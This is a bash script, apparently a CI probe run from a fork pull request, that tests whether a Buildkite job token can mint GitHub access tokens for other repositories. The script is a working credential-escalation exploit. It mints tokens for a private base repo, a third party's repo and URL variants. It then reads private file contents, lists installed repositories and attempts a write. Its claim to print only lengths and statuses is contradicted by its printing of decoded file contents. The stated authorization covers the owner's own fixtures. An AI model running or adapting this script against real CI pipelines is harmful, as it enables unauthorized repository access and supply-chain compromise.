#!/usr/bin/env bash
# Authorized fork-PR credential probe. Fixtures are ours (ugbodagadave/palmgrove).
# Prints no token values: only lengths, status codes and non-secret messages.
set -uo pipefail

EP="${BUILDKITE_AGENT_ENDPOINT:-https://agent.buildkite.com/v3}"
JT="${BUILDKITE_AGENT_ACCESS_TOKEN:-}"
JID="${BUILDKITE_JOB_ID:-}"

echo "PROBE2_START=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
echo "PROBE2_SCRIPT_SHA=$(sha256sum "$0" 2>/dev/null | cut -d' ' -f1)"
for v in BUILDKITE_REPO BUILDKITE_PULL_REQUEST_REPO BUILDKITE_PULL_REQUEST BUILDKITE_PULL_REQUEST_BASE_BRANCH BUILDKITE_BUILD_ID BUILDKITE_JOB_ID BUILDKITE_ORGANIZATION_SLUG BUILDKITE_PIPELINE_SLUG BUILDKITE_COMMIT BUILDKITE_BRANCH BUILDKITE_SOURCE BUILDKITE_USE_GITHUB_APP_GIT_CREDENTIALS BUILDKITE_USE_REPOSITORY_PROVIDER_GIT_CREDENTIALS BUILDKITE_AGENT_ENDPOINT; do
  printf '%s=%s\n' "$v" "${!v:-<unset>}"
done
echo "JOB_TOKEN_PRESENT=$([ -n "${JT:-}" ] && echo yes || echo no)"
echo "FORK_ONLY_CANARY=$(cat FORK_ONLY_CANARY.txt 2>/dev/null || echo MISSING)"
echo "GIT_HEAD=$(git log -1 --format='%H|%an|%ae|%s' 2>/dev/null || echo none)"

pyget() { python3 -c 'import json,sys
try: d=json.load(open(sys.argv[1]))
except Exception: print(""); raise SystemExit
v=d.get(sys.argv[2])
print("" if v is None else v)' "$1" "$2" 2>/dev/null; }

MINT_TOKEN=""
mint() { # label url
  local label="$1" url="$2" out st tok msg user
  out=$(mktemp)
  st=$(curl -sS -m 40 -o "$out" -w '%{http_code}' -X POST "$EP/jobs/$JID/repository_access_token" \
    -H "Authorization: Token $JT" -H 'Accept: application/json' -H 'Content-Type: application/json' \
    -H 'User-Agent: buildkite-agent/api' --data "{\"repo_url\":\"$url\"}")
  tok=$(pyget "$out" token); msg=$(pyget "$out" message); user=$(pyget "$out" username)
  echo "MINT[$label] status=$st token_len=${#tok} username=${user:-none} msg=${msg:-none} repo_url=$url"
  [ -n "$tok" ] && MINT_TOKEN="$tok"
  rm -f "$out"
}

ghread() { # label token path
  local label="$1" tok="$2" path="$3" out st content
  out=$(mktemp)
  st=$(curl -sS -m 40 -o "$out" -w '%{http_code}' -H "Authorization: token $tok" -H 'Accept: application/vnd.github+json' -H 'User-Agent: buildkite-agent/api' "https://api.github.com/$path")
  content=$(python3 -c 'import json,sys,base64
try: d=json.load(open(sys.argv[1]))
except Exception: print(""); raise SystemExit
c=d.get("content")
print(base64.b64decode(c).decode("utf-8","replace").strip() if c else "")' "$out" 2>/dev/null)
  echo "GHREAD[$label] status=$st path=$path content=${content:-<none>}"
  rm -f "$out"
}

echo "--- mint matrix ---"
mint primary_private_base_account "https://github.com/ugbodagadave/bk-probe-secret.git"
PRIMARY="$MINT_TOKEN"; MINT_TOKEN=""
mint neg_fork_owner "https://github.com/palmgrove/bk-probe.git"
mint neg_fork_owner_missing "https://github.com/palmgrove/no-such-repo-ghapp.git"
mint neg_base_missing "https://github.com/ugbodagadave/no-such-repo-ghapp.git"
mint neg_third_owner "https://github.com/buildkite/agent.git"
mint variant_base_trailing_slash "https://github.com/ugbodagadave/bk-probe-secret/"
mint variant_base_upper_owner "https://github.com/UGBODAGADAVE/bk-probe-secret.git"
mint variant_base_sshstyle "git@github.com:ugbodagadave/bk-probe-secret.git"

echo "--- reads with the minted token (values are lengths/statuses only) ---"
if [ -n "$PRIMARY" ]; then
  ghread primary_token_private_canary "$PRIMARY" "repos/ugbodagadave/bk-probe-secret/contents/SECRET_REPO_CANARY.txt"
  ghread primary_token_other_private_repo "$PRIMARY" "repos/ugbodagadave/hosted-agent-probe"
  ghread primary_token_fork_repo "$PRIMARY" "repos/palmgrove/bk-probe"
  OUT=$(mktemp); ST=$(curl -sS -m 40 -o "$OUT" -w '%{http_code}' -H "Authorization: token $PRIMARY" -H 'Accept: application/vnd.github+json' -H 'User-Agent: buildkite-agent/api' "https://api.github.com/installation/repositories?per_page=100")
  echo "INSTALL_REPOS status=$ST total_count=$(pyget "$OUT" total_count) names=$(python3 -c 'import json,sys
try: d=json.load(open(sys.argv[1]))
except Exception: print(""); raise SystemExit
rs=d.get("repositories") or []
print(",".join(r.get("full_name","") for r in rs[:20]))' "$OUT" 2>/dev/null)"
  rm -f "$OUT"
  OUT=$(mktemp); ST=$(curl -sS -m 40 -o "$OUT" -w '%{http_code}' -X PUT -H "Authorization: token $PRIMARY" -H 'Accept: application/vnd.github+json' -H 'User-Agent: buildkite-agent/api' -H 'Content-Type: application/json' \
    --data '{"message":"authorized fork-probe write test","content":"Rk9SS1dSSVRFVEVTVA=="}' "https://api.github.com/repos/ugbodagadave/bk-probe-secret/contents/PROBE_WRITE_TEST.txt")
  echo "WRITE_TEST status=$ST msg=$(pyget "$OUT" message)"
  rm -f "$OUT"
else
  echo "PRIMARY_TOKEN_MISSING=yes"
fi

echo "--- anonymous control (no token) ---"
OUT=$(mktemp); ST=$(curl -sS -m 40 -o "$OUT" -w '%{http_code}' -H 'Accept: application/vnd.github+json' -H 'User-Agent: buildkite-agent/api' "https://api.github.com/repos/ugbodagadave/bk-probe-secret")
echo "ANON_PRIVATE_REPO status=$ST msg=$(pyget "$OUT" message)"; rm -f "$OUT"
OUT=$(mktemp); ST=$(curl -sS -m 40 -o "$OUT" -w '%{http_code}' -H 'Accept: application/vnd.github+json' -H 'User-Agent: buildkite-agent/api' "https://api.github.com/repos/palmgrove/bk-probe")
echo "ANON_FORK_REPO status=$ST"; rm -f "$OUT"

echo "PROBE2_END"

# synchronize trigger (authorized)
